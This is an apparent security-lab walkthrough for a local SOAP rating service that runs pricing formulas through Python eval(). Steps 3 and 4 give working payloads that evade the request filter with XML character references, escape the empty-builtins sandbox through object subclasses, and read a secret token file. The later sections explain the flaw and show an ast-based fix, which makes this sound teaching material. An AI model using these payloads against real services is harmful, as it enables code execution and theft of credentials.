# Walkthrough: SOAP rating formula and character references (SOAP-06)

**Engine:** Python `eval()` on CPython 3.12 (worker `api-soap-rating`) · **Account:** `marcus.lindqvist` ·
**API:** SOAP 1.1, `http://127.0.0.1:8580/soap/RatingService`

Every request in this walkthrough is the same envelope with a different `<formula>`:

```bash
curl -s http://127.0.0.1:8580/soap/RatingService \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexaflow:rating#QuoteDiscount"' \
  -H 'X-API-Key: <your key from /account>' \
  --data-binary @- <<'EOF'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:q="urn:nexaflow:rating">
  <soap:Body>
    <q:QuoteDiscount>
      <customerAccount>KRD-10053</customerAccount>
      <subtotal>12500.00</subtotal>
      <quantity>50</quantity>
      <formula>subtotal * 0.05 if customer.segment == 'Gold' else 0</formula>
    </q:QuoteDiscount>
  </soap:Body>
</soap:Envelope>
EOF
```

## 1. Quote a discount

Sign in as `marcus.lindqvist` and copy the key from **My account → API access**. The request above is the
example from the WSDL (*Formulas use subtotal, quantity, customer.segment, customer.region and customer.years,
arithmetic, comparisons, x if condition else y, and min, max, round and abs*):

```xml
<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><tns:QuoteDiscountResponse xmlns:tns="urn:nexaflow:rating"><customerAccount>KRD-10053</customerAccount><discount>625.0</discount><numeric>true</numeric><currency>GBP</currency></tns:QuoteDiscountResponse></soap:Body></soap:Envelope>
```

## 2. Meet the request policy

The syntax is Python's. A formula that reaches beyond the quote, `().__class__`, is turned away:

```xml
<soap:Fault><faultcode>soap:Client</faultcode><faultstring xml:lang="en">The request was blocked by the request policy.</faultstring><detail><nf:error xmlns:nf="urn:nexaflow:faults"><nf:code>request_blocked</nf:code><nf:rule>RS-1001</nf:rule></nf:error></detail></soap:Fault>
```

So is `open('/etc/hostname')`. The WSDL says *requests pass the platform's request policy before they reach the
rating engine*: the policy looks at the request itself, before the XML is parsed.

## 3. Say it differently in XML

XML has numeric character references: `&#95;` is an underscore once the document is parsed. The bytes of the
request no longer contain `__`:

```xml
      <formula>().&#95;&#95;class&#95;&#95;</formula>
```

```xml
...<discount>&lt;class 'tuple'&gt;</discount><numeric>false</numeric>...
```

The formula reached the engine and was evaluated as Python: the policy and the engine see two different
versions of the same request. One step further, to the base of every class:

```xml
      <formula>().&#95;&#95;class&#95;&#95;.&#95;&#95;base&#95;&#95;.&#95;&#95;subclasses&#95;&#95;()[0]</formula>
```

```xml
...<discount>&lt;class 'type'&gt;</discount>...
```

## 4. Read the node token

The formula runs with an empty `__builtins__`, so `open` is not a name. `warnings.catch_warnings` keeps a
reference to the `warnings` module, whose globals include the real builtins. Find the class among `object`'s
subclasses, create one, and open the token file (`['open'](` passes: the policy only matches the characters
`open(` in a row):

```xml
      <formula>[c for c in ().&#95;&#95;class&#95;&#95;.&#95;&#95;base&#95;&#95;.&#95;&#95;subclasses&#95;&#95;() if c.&#95;&#95;name&#95;&#95; == 'catch_warnings'][0]()._module.&#95;&#95;builtins&#95;&#95;['open']('/srv/worker/secrets/node-token').read()</formula>
```

```xml
<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><tns:QuoteDiscountResponse xmlns:tns="urn:nexaflow:rating"><customerAccount>KRD-10053</customerAccount><discount>'00317a6c93236cedb40d2dc4549b54fe'</discount><numeric>false</numeric><currency>GBP</currency></tns:QuoteDiscountResponse></soap:Body></soap:Envelope>
```

The lab page reports *The rendering node's private token was read and returned by api.soap.rating*. The token
changes with every reset.

## 5. Why it works

`rating_policy()` lower-cases the raw request body and refuses it when it contains `__`, `import` or `open(`.
NexaFlow then parses the envelope, which decodes `&#95;` to `_`, and sends the decoded formula to the rating
service. `vulnerable_quote()` evaluates it with `eval(formula, {"__builtins__": {}, …}, names)`: removing the
builtins does not remove the object graph, and from any literal Python reaches every loaded class.

## 6. The fix

Switch to the patched build and repeat step 4:

```xml
<soap:Fault><faultcode>soap:Client</faultcode><faultstring xml:lang="en">The formula is not valid: unsupported expression.</faultstring><detail><nf:error xmlns:nf="urn:nexaflow:faults"><nf:code>rejected</nf:code></nf:error></detail></soap:Fault>
```

`secure_quote()` parses the formula with `ast` and interprets only numbers, strings, the quote's names,
arithmetic, comparisons, conditional expressions and `min`, `max`, `round` and `abs`; attribute access is limited
to `customer.segment`, `customer.region` and `customer.years`. The formula of step 1 still gives `625.0`. The fix
is in the engine, not in the policy: whatever encoding reaches it, there is nothing else to evaluate.
